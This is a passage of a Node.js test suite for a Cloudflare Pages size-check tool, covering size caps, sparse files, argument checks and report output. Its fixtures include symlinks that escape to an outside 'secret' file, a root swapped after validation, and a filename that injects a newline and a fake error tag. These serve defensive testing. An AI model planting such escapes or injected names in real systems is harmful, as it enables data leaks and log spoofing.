// Targeted tests for tools/cloudflare-pages/check-size.mjs.
// Every temporary fixture is created under os.tmpdir() with mkdtempSync and
// removed only through its own t.after cleanup; nothing outside owned temp
// directories (and no real cwd/config/secret path) is ever deleted.

import test, { after } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import {
  chmodSync,
  closeSync,
  existsSync,
  ftruncateSync,
  linkSync,
  lstatSync,
  mkdirSync,
  mkdtempSync,
  openSync,
  readFileSync,
  readdirSync,
  renameSync,
  rmSync,
  symlinkSync,
  unlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, parse, relative, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';

import {
  checkStaticDirectory,
  HARD_CAP_BYTES,
  MAX_FILE_COUNT,
  REQUIRED_ENTRIES,
  validateHtmlEntry,
  validateRoot,
} from './check-size.mjs';
import { loadParsers } from './parsers.mjs';

const HERE = dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = resolve(HERE, '..', '..');
const CLI = join(HERE, 'check-size.mjs');

const TRACKED_HTML = readFileSync(join(REPO_ROOT, 'apps', 'd2s-web', 'web', 'index.html'));
const VALID_HTML = TRACKED_HTML;
const VALID_JS = Buffer.from(
  'const wasmUrl = new URL("d2s_web_bg.wasm", import.meta.url);\nexport default wasmUrl;\n',
);
const VALID_DTS = Buffer.from('export default function init(): Promise<void>;\n');
const VALID_WASM_DTS = Buffer.from('export {};\n');
const VALID_WASM = Buffer.from([
  0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
]);

// Shared fake pinned toolchain fixture: fake wasm-bindgen 0.2.130 reading
// canonical reference outputs from FAKE_BINDGEN_REF_DIR. Tests can override
// both that directory and the fake script environment to exercise mismatch,
// missing/mismatched tool, and d.ts cases without compiling Rust.
const TEST_HARNESS = mkdtempSync(join(tmpdir(), 'd2s-cf-pages-harness-'));
after(() => {
  rmSync(TEST_HARNESS, { recursive: true, force: true });
});
const FAKE_RAW_WASM_PATH = join(TEST_HARNESS, 'raw-d2s_web.wasm');
writeFileSync(FAKE_RAW_WASM_PATH, VALID_WASM);
const DEFAULT_REF_DIR = join(TEST_HARNESS, 'ref');
mkdirSync(DEFAULT_REF_DIR);
writeFileSync(join(DEFAULT_REF_DIR, 'd2s_web.js'), VALID_JS);
writeFileSync(join(DEFAULT_REF_DIR, 'd2s_web.d.ts'), VALID_DTS);
writeFileSync(join(DEFAULT_REF_DIR, 'd2s_web_bg.wasm.d.ts'), VALID_WASM_DTS);
writeFileSync(join(DEFAULT_REF_DIR, 'd2s_web_bg.wasm'), VALID_WASM);
const FAKE_BINDGEN_PATH = join(TEST_HARNESS, 'wasm-bindgen');
writeFileSync(
  FAKE_BINDGEN_PATH,
  `#!/usr/bin/env node
const fs = require('node:fs');
const path = require('node:path');
const args = process.argv.slice(2);
if (args.includes('--version')) {
  process.stdout.write((process.env.FAKE_BINDGEN_VERSION || 'wasm-bindgen 0.2.130') + '\\n');
  process.exit(0);
}
if (process.env.FAKE_BINDGEN_FAIL) {
  process.stderr.write('fake bindgen failure\\n');
  process.exit(7);
}
const valueOf = (flag) => args[args.indexOf(flag) + 1];
const outDir = valueOf('--out-dir');
const outName = valueOf('--out-name');
const refDir = process.env.FAKE_BINDGEN_REF_DIR;
if (!outDir || !outName || !refDir) {
  process.stderr.write('fake bindgen missing args/ref dir\\n');
  process.exit(8);
}
fs.mkdirSync(outDir, { recursive: true });
for (const suffix of ['.js', '.d.ts', '_bg.wasm.d.ts', '_bg.wasm']) {
  const src = path.join(refDir, outName + suffix);
  if (fs.existsSync(src)) fs.copyFileSync(src, path.join(outDir, outName + suffix));
}
`,
);
chmodSync(FAKE_BINDGEN_PATH, 0o755);
const PINNED_REF = Object.freeze({
  bindgenVersion: 'wasm-bindgen 0.2.130',
  html: VALID_HTML,
  js: VALID_JS,
  dts: VALID_DTS,
  wasmDts: VALID_WASM_DTS,
  policy: Object.freeze({
    html: 'tracked-source-exact-bytes',
    js: 'fresh-pinned-bindgen-output-exact-bytes',
    declarations: 'fresh-pinned-bindgen-output-exact-bytes-if-present',
    wasm: 'webassembly-header-nonempty-under-25MiB-cap',
  }),
});
const TEST_ENV = {
  ...process.env,
  D2S_RAW_WASM: FAKE_RAW_WASM_PATH,
  D2S_BINDGEN: FAKE_BINDGEN_PATH,
  FAKE_BINDGEN_REF_DIR: DEFAULT_REF_DIR,
};
for (const key of ['FAKE_BINDGEN_VERSION', 'FAKE_BINDGEN_FAIL']) {
  delete TEST_ENV[key];
}

function tempDir(t, prefix) {
  const dir = mkdtempSync(join(tmpdir(), `d2s-cf-pages-${prefix}-`));
  t.after(() => {
    rmSync(dir, { recursive: true, force: true });
  });
  return dir;
}

function writeValidPages(dir, overrides = {}) {
  mkdirSync(dir, { recursive: true });
  const files = {
    'index.html': VALID_HTML,
    'd2s_web.js': VALID_JS,
    'd2s_web_bg.wasm': VALID_WASM,
    ...overrides,
  };
  for (const [name, content] of Object.entries(files)) {
    if (content === null) continue;
    const target = join(dir, name);
    mkdirSync(dirname(target), { recursive: true });
    writeFileSync(target, content);
  }
  return files;
}

function checkStaticDirectoryPinned(rootInfo, options = {}) {
  return checkStaticDirectory(rootInfo, { pinnedRef: PINNED_REF, ...options });
}

function makeSparseFile(path, size) {
  const fd = openSync(path, 'wx');
  try {
    ftruncateSync(fd, size);
  } finally {
    closeSync(fd);
  }
}

function sha256(buffer) {
  return createHash('sha256').update(buffer).digest('hex');
}

function runCli(args, options = {}) {
  return spawnSync(process.execPath, [CLI, ...args], {
    cwd: options.cwd ?? REPO_ROOT,
    encoding: 'utf8',
    env: { ...TEST_ENV, ...(options.env ?? {}) },
    timeout: 120_000,
    maxBuffer: 16 * 1024 * 1024,
  });
}

test('valid bundle passes, report names bytes and sha256 exactly', (t) => {
  const rootDir = tempDir(t, 'valid');
  const pages = join(rootDir, 'pages');
  const reportPath = join(rootDir, 'report.json');
  const files = writeValidPages(pages, {
    'd2s_web.d.ts': Buffer.from('export default function init(): Promise<void>;\n'),
    'sub/extra.d.ts': Buffer.from('// nested declarative types\n'),
  });
  const result = runCli(['--root', pages, '--json', reportPath]);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(readFileSync(reportPath, 'utf8'));
  assert.equal(report.schema, 'd2s-cloudflare-pages-size-report-v1');
  assert.equal(report.limitBytes, 26_214_400);
  assert.equal(report.limitBytes, HARD_CAP_BYTES);
  assert.equal(report.maxFileCount, MAX_FILE_COUNT);
  assert.equal(report.budgetBasis, 'uncompressed_file_bytes');
  assert.equal(report.withinLimit, true);
  assert.equal(report.violations.length, 0);
  assert.equal(report.warnings.length, 0);
  assert.equal(report.entryPoints.html, REQUIRED_ENTRIES.html);
  assert.equal(report.entryPoints.js, REQUIRED_ENTRIES.js);
  assert.equal(report.entryPoints.wasm, REQUIRED_ENTRIES.wasm);
  const expectedNames = ['d2s_web.d.ts', 'd2s_web.js', 'd2s_web_bg.wasm', 'index.html', 'sub/extra.d.ts'];
  assert.deepEqual(report.files.map((f) => f.relativePath), expectedNames);
  for (const entry of report.files) {
    assert.deepEqual(Object.keys(entry).sort(), ['bytes', 'relativePath', 'sha256']);
    const content = entry.relativePath === 'sub/extra.d.ts'
      ? files['sub/extra.d.ts']
      : files[entry.relativePath];
    assert.equal(entry.bytes, content.length);
    assert.equal(entry.sha256, sha256(content));
    assert.match(entry.sha256, /^[0-9a-f]{64}$/);
  }
  assert.equal(report.fileCount, expectedNames.length);
  assert.equal(
    report.totalBytes,
    report.files.reduce((sum, entry) => sum + entry.bytes, 0),
  );
  const expectedLargest = report.files.reduce((best, entry) =>
    best === null || entry.bytes > best.bytes ? entry : best, null);
  assert.equal(report.largestFile.relativePath, expectedLargest.relativePath);
  assert.equal(report.largestFile.bytes, expectedLargest.bytes);
  assert.equal(report.nonUtf8FileNameCount, 0);
  assert.equal(report.wasmOptVersion, null);
  assert.equal(report.traversalMode, 'dirfd');
  assert.equal(report.rootIdentityRevalidated, true);
  // Human output lists every file with exact bytes and sha256.
  for (const entry of report.files) {
    assert.ok(result.stdout.includes(`"${entry.relativePath}" ${entry.bytes} bytes sha256=${entry.sha256}`));
  }
  // No absolute host paths, hostname, cwd or private strings in the report.
  const rawReport = readFileSync(reportPath, 'utf8');
  assert.ok(!rawReport.includes(rootDir));
  assert.ok(!rawReport.includes(REPO_ROOT));
  assert.ok(!rawReport.includes(tmpdir()));
  const insideNames = readdirSync(rootDir).sort();
  assert.deepEqual(insideNames, ['pages', 'report.json']);
});

test('exact 25 MiB file is allowed (headroom zero)', (t) => {
  const rootDir = tempDir(t, 'exactcap');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);
  makeSparseFile(join(pages, 'payload.bin'), HARD_CAP_BYTES);
  const reportPath = join(rootDir, 'exact.json');
  const result = runCli(['--root', pages, '--json', reportPath]);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(readFileSync(reportPath, 'utf8'));
  assert.equal(report.withinLimit, true);
  const payload = report.files.find((f) => f.relativePath === 'payload.bin');
  assert.equal(payload.bytes, 26_214_400);
  assert.equal(payload.sha256, sha256(Buffer.alloc(HARD_CAP_BYTES)));
  assert.equal(report.largestFile.relativePath, 'payload.bin');
  assert.equal(report.limitBytes - report.largestFile.bytes, 0);
  assert.ok(result.stdout.includes('headroom 0 bytes'));
});

test('cap + 1 byte fails with typed error, relative filename and exact bytes', (t) => {
  const rootDir = tempDir(t, 'cap-limit-plus-one');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);
  makeSparseFile(join(pages, 'almost.bin'), HARD_CAP_BYTES + 1);
  const reportPath = join(rootDir, 'over.json');
  // Environment variables must not raise/bypass the immutable cap.
  const env = {
    ...process.env,
    D2S_CLOUDFLARE_MAX_FILE_BYTES: '999999999',
    CLOUDFLARE_PAGES_MAX_FILE_BYTES: '999999999',
    D2S_SIZE_CAP: '999999999',
    MAX_FILE_BYTES: '999999999',
  };
  const result = runCli(['--root', pages, '--json', reportPath], { env });
  assert.equal(result.status, 1);
  assert.match(result.stderr, /\[ERR_FILE_TOO_LARGE\] "almost\.bin" bytes=26214401/);
  assert.ok(result.stderr.includes('26214401'));
  const report = JSON.parse(readFileSync(reportPath, 'utf8'));
  assert.equal(report.withinLimit, false);
  assert.equal(report.limitBytes, 26_214_400);
  assert.equal(report.violations.length, 1);
  assert.equal(report.violations[0].code, 'ERR_FILE_TOO_LARGE');
  assert.equal(report.violations[0].relativePath, 'almost.bin');
  assert.equal(report.violations[0].bytes, HARD_CAP_BYTES + 1);
  const almost = report.files.find((f) => f.relativePath === 'almost.bin');
  assert.equal(almost.bytes, HARD_CAP_BYTES + 1);
  assert.equal(almost.sha256, null);
});

test('sparse huge file is rejected without reading its contents', (t) => {
  const rootDir = tempDir(t, 'sparse-huge');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);
  const hugeBytes = 5 * 1024 * 1024 * 1024; // 5 GiB sparse
  makeSparseFile(join(pages, 'huge.bin'), hugeBytes);
  const started = Date.now();
  const result = runCli(['--root', pages]);
  const elapsed = Date.now() - started;
  assert.equal(result.status, 1);
  assert.match(result.stderr, /\[ERR_FILE_TOO_LARGE\] "huge\.bin" bytes=5368709120/);
  assert.ok(elapsed < 30_000, `sparse huge rejection took too long: ${elapsed}ms`);
  assert.ok(result.stdout.includes('"huge.bin" 5368709120 bytes sha256=unavailable'));
});

test('symlinked file is rejected and never followed outside the root', (t) => {
  const rootDir = tempDir(t, 'symlink-file');
  const outside = tempDir(t, 'outside-file');
  const secret = join(outside, 'secret.txt');
  writeFileSync(secret, 'outside-secret-bytes-never-hashed');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);
  symlinkSync(secret, join(pages, 'leak.txt'));
  const reportPath = join(rootDir, 'symlink.json');
  const result = runCli(['--root', pages, '--json', reportPath]);
  assert.equal(result.status, 1);
  assert.match(result.stderr, /\[ERR_SYMLINK\] "leak\.txt"/);
  assert.ok(!result.stdout.includes('outside-secret-bytes-never-hashed'));
  assert.ok(!result.stdout.includes('leak.txt'));
  const report = JSON.parse(readFileSync(reportPath, 'utf8'));
  assert.equal(report.withinLimit, false);
  assert.equal(report.files.some((f) => f.relativePath === 'leak.txt'), false);
  assert.deepEqual(
    report.violations.map((v) => [v.code, v.relativePath]),
    [['ERR_SYMLINK', 'leak.txt']],
  );
  assert.equal(readFileSync(secret, 'utf8'), 'outside-secret-bytes-never-hashed');
});

test('symlinked directory escape is rejected and not traversed', (t) => {
  const rootDir = tempDir(t, 'symlink-dir');
  const outside = tempDir(t, 'outside-dir');
  writeFileSync(join(outside, 'outside-name.txt'), 'outside-dir-content');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);
  symlinkSync(outside, join(pages, 'linked-dir'));
  const result = runCli(['--root', pages]);
  assert.equal(result.status, 1);
  assert.match(result.stderr, /\[ERR_SYMLINK\] "linked-dir"/);
  assert.ok(!result.stdout.includes('outside-name.txt'));
  assert.ok(!result.stdout.includes('linked-dir/outside-name.txt'));
});

test('symlink as --root itself is rejected without following it', (t) => {
  const rootDir = tempDir(t, 'root-symlink');
  const realPages = join(rootDir, 'real-pages');
  writeValidPages(realPages);
  const linkRoot = join(rootDir, 'link-pages');
  symlinkSync(realPages, linkRoot);
  const result = runCli(['--root', linkRoot]);
  assert.equal(result.status, 2);
  assert.match(result.stderr, /\[ERR_ROOT_SYMLINK\]/);
});

test('missing root, file-as-root, filesystem root and blocked path fail typed without creating anything', (t) => {
  const rootDir = tempDir(t, 'missing-root');
  const missing = join(rootDir, 'does-not-exist');
  const missingResult = runCli(['--root', missing]);
  assert.equal(missingResult.status, 2);
  assert.match(missingResult.stderr, /\[ERR_ROOT_MISSING\]/);
  assert.equal(existsSync(missing), false);

  const fileRoot = join(rootDir, 'not-a-dir.txt');
  writeFileSync(fileRoot, 'x');
  const fileResult = runCli(['--root', fileRoot]);
  assert.equal(fileResult.status, 2);
  assert.match(fileResult.stderr, /\[ERR_ROOT_NOT_DIR\]/);
  assert.equal(readFileSync(fileRoot, 'utf8'), 'x');

  const filesystemRoot = parse(process.cwd()).root;
  const fsRootResult = runCli(['--root', filesystemRoot]);
  assert.equal(fsRootResult.status, 2);
  assert.match(fsRootResult.stderr, /\[ERR_ROOT_UNSAFE\]/);

  // Literal /blockedprivate/ must not be created or scanned if absent.
  const blocked = '/blockedprivate';
  if (!existsSync(blocked)) {
    const blockedResult = runCli(['--root', blocked]);
    assert.equal(blockedResult.status, 2);
    assert.match(blockedResult.stderr, /\[ERR_ROOT_MISSING\]/);
    assert.equal(existsSync(blocked), false);

    const validPages = join(rootDir, 'pages');
    writeValidPages(validPages);
    const blockedJson = runCli(['--root', validPages, '--json', `${blocked}/report.json`]);
    assert.equal(blockedJson.status, 2);
    assert.match(blockedJson.stderr, /\[ERR_JSON_PATH\]/);
    assert.equal(existsSync(blocked), false);
  }

  const traversalMissing = join('..', `d2s-cf-pages-missing-${process.pid}-${Date.now()}`);
  const traversalResult = runCli(['--root', traversalMissing], { cwd: rootDir });
  assert.equal(traversalResult.status, 2);
  assert.match(traversalResult.stderr, /\[ERR_ROOT_MISSING\]/);
  assert.equal(existsSync(resolve(rootDir, traversalMissing)), false);
});

test('missing roots/files and empty or malformed required entries fail closed', (t) => {
  const rootDir = tempDir(t, 'missing-entries');

  // Empty directory: every required entry missing.
  const emptyDir = join(rootDir, 'empty');
  mkdirSync(emptyDir);
  const emptyResult = runCli(['--root', emptyDir, '--json', join(rootDir, 'empty.json')]);
  assert.equal(emptyResult.status, 1);
  for (const name of ['index.html', 'd2s_web.js', 'd2s_web_bg.wasm']) {
    assert.match(emptyResult.stderr, new RegExp(`\\[ERR_MISSING_ENTRY\\] "${name.replace('.', '\\.')}"`));
  }
  assert.equal(JSON.parse(readFileSync(join(rootDir, 'empty.json'), 'utf8')).withinLimit, false);

  // Empty files are not accepted by name scan.
  const emptyFiles = join(rootDir, 'empty-files');
  writeValidPages(emptyFiles, {
    'index.html': Buffer.alloc(0),
    'd2s_web.js': Buffer.alloc(0),
    'd2s_web_bg.wasm': Buffer.alloc(0),
  });
  const emptyFilesResult = runCli(['--root', emptyFiles]);
  assert.equal(emptyFilesResult.status, 1);
  assert.match(emptyFilesResult.stderr, /\[ERR_EMPTY_ENTRY\] "index\.html"/);
  assert.match(emptyFilesResult.stderr, /\[ERR_EMPTY_ENTRY\] "d2s_web\.js"/);
  assert.match(emptyFilesResult.stderr, /\[ERR_EMPTY_ENTRY\] "d2s_web_bg\.wasm"/);

  // Text renamed to .wasm is not a wasm module.
  const fakeWasm = join(rootDir, 'fake-wasm');
  writeValidPages(fakeWasm, { 'd2s_web_bg.wasm': Buffer.from('this is plain text') });
  const fakeResult = runCli(['--root', fakeWasm]);
  assert.equal(fakeResult.status, 1);
  assert.match(fakeResult.stderr, /\[ERR_INVALID_WASM\] "d2s_web_bg\.wasm"/);
  assert.ok(fakeResult.stderr.includes(`bytes=${Buffer.byteLength('this is plain text')}`));

  // Wrong wasm version is rejected as well.
  const wrongVersion = join(rootDir, 'wrong-version');
  writeValidPages(wrongVersion, {
    'd2s_web_bg.wasm': Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x02, 0x00, 0x00, 0x00]),
  });
  const wrongVersionResult = runCli(['--root', wrongVersion]);
  assert.equal(wrongVersionResult.status, 1);
  assert.match(wrongVersionResult.stderr, /\[ERR_INVALID_WASM\] "d2s_web_bg\.wasm"/);

  // Extra wasm module with invalid magic is rejected too.
  const badExtraWasm = join(rootDir, 'bad-extra-wasm');
  writeValidPages(badExtraWasm, { 'chunk.wasm': Buffer.from('not-a-wasm') });
  const badExtraResult = runCli(['--root', badExtraWasm]);
  assert.equal(badExtraResult.status, 1);
  assert.match(badExtraResult.stderr, /\[ERR_INVALID_WASM\] "chunk\.wasm"/);

  // HTML that does not bootstrap ./d2s_web.js is rejected.
  const badHtml = join(rootDir, 'bad-html');
  writeValidPages(badHtml, { 'index.html': Buffer.from('<!DOCTYPE html><body>no script</body>') });
  const badHtmlResult = runCli(['--root', badHtml]);
  assert.equal(badHtmlResult.status, 1);
  assert.match(badHtmlResult.stderr, /\[ERR_HTML_JS_REF\] "index\.html"/);

  // JS glue that is not exactly the fresh pinned wasm-bindgen output is
  // rejected (no semantic allow-list; exact output equality is the gate).
  const badJs = join(rootDir, 'bad-js');
  writeValidPages(badJs, { 'd2s_web.js': Buffer.from('export default async function init() {}') });
  const badJsResult = runCli(['--root', badJs]);
  assert.equal(badJsResult.status, 1);
  assert.match(badJsResult.stderr, /\[ERR_JS_NOT_PINNED_OUTPUT\] "d2s_web\.js"/);

  const missingRef = join(rootDir, 'missing-ref');
  writeValidPages(missingRef, {
    'd2s_web.js': Buffer.from('const u = new URL("other_bg.wasm", import.meta.url);\n'),
  });
  const missingRefResult = runCli(['--root', missingRef]);
  assert.equal(missingRefResult.status, 1);
  assert.match(missingRefResult.stderr, /\[ERR_JS_NOT_PINNED_OUTPUT\] "d2s_web\.js"/);
  assert.ok(!missingRefResult.stderr.includes('other_bg.wasm'), 'offending specifier must not be echoed');

  // A directory named like a required entry is not a file.
  const dirEntry = join(rootDir, 'dir-entry');
  writeValidPages(dirEntry, { 'index.html': null });
  mkdirSync(join(dirEntry, 'index.html'));
  const dirEntryResult = runCli(['--root', dirEntry]);
  assert.equal(dirEntryResult.status, 1);
  assert.match(dirEntryResult.stderr, /\[ERR_MISSING_ENTRY\] "index\.html"/);
});

test('non-regular entries (FIFO) are rejected', (t) => {
  if (process.platform === 'win32') {
    t.skip('mkfifo is not available on Windows');
    return;
  }
  const rootDir = tempDir(t, 'fifo');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);
  const fifoPath = join(pages, 'pipe.bin');
  const mk = spawnSync('mkfifo', [fifoPath], { encoding: 'utf8' });
  if (mk.status !== 0) {
    t.skip(`mkfifo unavailable: ${mk.error ?? mk.stderr}`);
    return;
  }
  const result = runCli(['--root', pages]);
  assert.equal(result.status, 1);
  assert.match(result.stderr, /\[ERR_NON_REGULAR\] "pipe\.bin"/);
});

test('unreadable regular files fail typed with exact bytes', (t) => {
  if (typeof process.getuid === 'function' && process.getuid() === 0) {
    t.skip('root can read chmod 000 files');
    return;
  }
  const rootDir = tempDir(t, 'unreadable');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);
  const locked = join(pages, 'locked.bin');
  writeFileSync(locked, Buffer.from('locked-bytes'));
  chmodSync(locked, 0o000);
  t.after(() => {
    try {
      chmodSync(locked, 0o600);
    } catch {
      // Owned temp cleanup tolerates an already-removed file.
    }
  });
  const reportPath = join(rootDir, 'unreadable.json');
  const result = runCli(['--root', pages, '--json', reportPath]);
  assert.equal(result.status, 1);
  assert.match(result.stderr, /\[ERR_UNREADABLE_FILE\] "locked\.bin" bytes=12/);
  const report = JSON.parse(readFileSync(reportPath, 'utf8'));
  assert.equal(report.withinLimit, false);
  const entry = report.files.find((f) => f.relativePath === 'locked.bin');
  assert.equal(entry.bytes, 12);
  assert.equal(entry.sha256, null);
});

test('file-count gate rejects more than 20000 regular files', (t) => {
  const rootDir = tempDir(t, 'too-many');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);
  const source = join(pages, 'd2s_web.js');
  const linkCount = MAX_FILE_COUNT; // 3 required files + 20000 links > 20000
  for (let index = 0; index < linkCount; index += 1) {
    linkSync(source, join(pages, `link-${String(index).padStart(5, '0')}`));
  }
  const result = runCli(['--root', pages]);
  assert.equal(result.status, 1);
  assert.match(result.stderr, /\[ERR_TOO_MANY_FILES\]/);
});

test('non-UTF8 and control-character filenames are recorded safely', (t) => {
  const rootDir = tempDir(t, 'weird-names');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);
  const weirdText = 'evil"\n[ERR].bin';
  writeFileSync(join(pages, weirdText), Buffer.from('x'));
  // macOS/APFS rejects non-UTF8 filenames at the filesystem boundary; only
  // create/assert the raw-byte name where the platform permits it.
  let nonUtf8Created = false;
  const nonUtf8Name = Buffer.from([0x62, 0x61, 0x64, 0xff, 0x2e, 0x62, 0x69, 0x6e]); // bad\xff.bin
  const abs = Buffer.concat([Buffer.from(`${pages}/`), nonUtf8Name]);
  try {
    writeFileSync(abs, Buffer.from('y'));
    nonUtf8Created = true;
  } catch {
    nonUtf8Created = false;
  }
  const reportPath = join(rootDir, 'weird.json');
  const result = runCli(['--root', pages, '--json', reportPath]);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(readFileSync(reportPath, 'utf8'));
  assert.equal(report.withinLimit, true);
  assert.equal(report.nonUtf8FileNameCount, nonUtf8Created ? 1 : 0);
  const names = report.files.map((f) => f.relativePath);
  assert.ok(names.includes(weirdText));
  if (nonUtf8Created) {
    assert.ok(names.includes('bad\\xff.bin'));
    const escapeEntry = report.files.find((f) => f.relativePath === 'bad\\xff.bin');
    assert.equal(escapeEntry.bytes, 1);
    assert.equal(escapeEntry.sha256, sha256(Buffer.from('y')));
    assert.ok(result.stdout.includes('"bad\\\\xff.bin" 1 bytes'));
  }
  // Human listing JSON-quotes names; the embedded newline is escaped, not emitted raw.
  assert.ok(result.stdout.includes('"evil\\"\\n[ERR].bin" 1 bytes'));
  assert.ok(!result.stdout.includes('evil"\n[ERR].bin" 1 bytes'));
});

test('invalid arguments fail typed and write nothing', (t) => {
  const rootDir = tempDir(t, 'args');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);

  const noArgs = runCli([]);
  assert.equal(noArgs.status, 2);
  assert.match(noArgs.stderr, /\[ERR_ARGS\]/);

  const positional = runCli([pages]);
  assert.equal(positional.status, 2);
  assert.match(positional.stderr, /\[ERR_ARGS\]/);

  const unknown = runCli(['--root', pages, '--bogus']);
  assert.equal(unknown.status, 2);
  assert.match(unknown.stderr, /\[ERR_ARGS\]/);

  const missingValue = runCli(['--root']);
  assert.equal(missingValue.status, 2);
  assert.match(missingValue.stderr, /\[ERR_ARGS\]/);

  const dup = runCli(['--root', pages, '--root', pages]);
  assert.equal(dup.status, 2);
  assert.match(dup.stderr, /\[ERR_ARGS\]/);

  const badWarn = runCli(['--root', pages, '--warn-bytes', String(HARD_CAP_BYTES + 1)]);
  assert.equal(badWarn.status, 2);
  assert.match(badWarn.stderr, /\[ERR_ARGS\]/);

  const negativeWarn = runCli(['--root', pages, '--warn-bytes', '-1']);
  assert.equal(negativeWarn.status, 2);
  assert.match(negativeWarn.stderr, /\[ERR_ARGS\]/);

  const hugeWarn = runCli(['--root', pages, '--warn-bytes', '9'.repeat(30)]);
  assert.equal(hugeWarn.status, 2);
  assert.match(hugeWarn.stderr, /\[ERR_ARGS\]/);

  const badVersion = runCli(['--root', pages, '--wasm-opt-version', '/private/host/path']);
  assert.equal(badVersion.status, 2);
  assert.match(badVersion.stderr, /\[ERR_ARGS\]/);

  // Nothing was written into the cwd or fixture.
  assert.deepEqual(readdirSync(rootDir), ['pages']);
});

test('invalid --json destinations are rejected and never created or followed', (t) => {
  const rootDir = tempDir(t, 'json-args');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);

  const insideRoot = join(pages, 'report.json');
  const insideResult = runCli(['--root', pages, '--json', insideRoot]);
  assert.equal(insideResult.status, 2);
  assert.match(insideResult.stderr, /\[ERR_JSON_PATH\]/);
  assert.equal(existsSync(insideRoot), false);

  const missingParent = join(rootDir, 'missing-parent', 'report.json');
  const missingParentResult = runCli(['--root', pages, '--json', missingParent]);
  assert.equal(missingParentResult.status, 2);
  assert.match(missingParentResult.stderr, /\[ERR_JSON_PATH\]/);
  assert.equal(existsSync(join(rootDir, 'missing-parent')), false);

  const dirTarget = join(rootDir, 'report-dir');
  mkdirSync(dirTarget);
  const dirResult = runCli(['--root', pages, '--json', dirTarget]);
  assert.equal(dirResult.status, 2);
  assert.match(dirResult.stderr, /\[ERR_JSON_PATH\]/);
  assert.deepEqual(readdirSync(dirTarget), []);

  const trailingSlash = runCli(['--root', pages, '--json', `${join(rootDir, 'new-report')}/`]);
  assert.equal(trailingSlash.status, 2);
  assert.match(trailingSlash.stderr, /\[ERR_JSON_PATH\]/);
  assert.equal(existsSync(join(rootDir, 'new-report')), false);

  const outsideTarget = join(rootDir, 'real-target.json');
  writeFileSync(outsideTarget, '{"untouched":true}\n');
  const linkTarget = join(rootDir, 'report-link.json');
  symlinkSync(outsideTarget, linkTarget);
  const linkResult = runCli(['--root', pages, '--json', linkTarget]);
  assert.equal(linkResult.status, 2);
  assert.match(linkResult.stderr, /\[ERR_JSON_PATH\]/);
  assert.equal(readFileSync(outsideTarget, 'utf8'), '{"untouched":true}\n');
  assert.equal(lstatSync(linkTarget).isSymbolicLink(), true);
});

test('lower advisory warning threshold passes without raising the cap', (t) => {
  const rootDir = tempDir(t, 'warn-threshold');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);
  const reportPath = join(rootDir, 'warn.json');
  const result = runCli(['--root', pages, '--json', reportPath, '--warn-bytes', '4']);
  assert.equal(result.status, 0, result.stderr);
  assert.match(result.stderr, /\[WARN_FILE_OVER_WARN_THRESHOLD\]/);
  const report = JSON.parse(readFileSync(reportPath, 'utf8'));
  assert.equal(report.withinLimit, true);
  assert.equal(report.limitBytes, 26_214_400);
  assert.ok(report.warnings.length > 0);
  assert.ok(report.warnings.every((w) => w.bytes > 4));
});

test('invocation from inside and outside the repository writes nothing unintended', (t) => {
  const rootDir = tempDir(t, 'cwd');
  const elsewhere = tempDir(t, 'elsewhere');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages, { 'd2s_web.d.ts': VALID_DTS });

  const repoBefore = readdirSync(REPO_ROOT).sort();
  const outsideBefore = readdirSync(elsewhere).sort();

  const fromRepo = runCli(['--root', pages], { cwd: REPO_ROOT });
  assert.equal(fromRepo.status, 0, fromRepo.stderr);
  const fromOutside = runCli(['--root', pages], { cwd: elsewhere });
  assert.equal(fromOutside.status, 0, fromOutside.stderr);
  assert.equal(fromOutside.stdout, fromRepo.stdout);

  // Relative --root resolves against the invocation cwd and still writes nothing.
  const relativeFromOutside = runCli(['--root', './pages'], { cwd: rootDir });
  assert.equal(relativeFromOutside.status, 0, relativeFromOutside.stderr);
  assert.equal(relativeFromOutside.stdout, fromRepo.stdout);

  const relativeFromRepo = runCli(['--root', relative(REPO_ROOT, pages)], { cwd: REPO_ROOT });
  assert.equal(relativeFromRepo.status, 0, relativeFromRepo.stderr);
  assert.equal(relativeFromRepo.stdout, fromRepo.stdout);

  // Explicit --json writes only the requested file in the invocation cwd's target.
  const jsonResult = runCli(['--root', pages, '--json', './size-report.json'], { cwd: elsewhere });
  assert.equal(jsonResult.status, 0, jsonResult.stderr);
  assert.equal(existsSync(join(elsewhere, 'size-report.json')), true);

  assert.deepEqual(readdirSync(REPO_ROOT).sort(), repoBefore);
  assert.deepEqual(
    readdirSync(elsewhere).sort(),
    [...outsideBefore, 'size-report.json'].sort(),
  );
  assert.deepEqual(readdirSync(rootDir), ['pages']);
});


test('root replacement after validateRoot is detected and outside files are never scanned', (t) => {
  const rootDir = tempDir(t, 'root-swap');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages);
  // Outside directory has its own required entries plus a marker file that
  // would pass an unsuspecting scanner if the symlink were followed.
  writeValidPages(outside, {
    'outside-only.txt': Buffer.from('outside-only-content'),
  });
  const rootInfo = validateRoot(pages, rootDir);
  assert.equal(typeof rootInfo.identity, 'string');
  renameSync(pages, join(rootDir, 'original-pages'));
  symlinkSync(outside, pages);

  const result = checkStaticDirectoryPinned(rootInfo, { wasmOptVersion: 'wasm-opt version 133 (version_133)' });
  assert.equal(result.withinLimit, false);
  assert.equal(result.report.withinLimit, false);
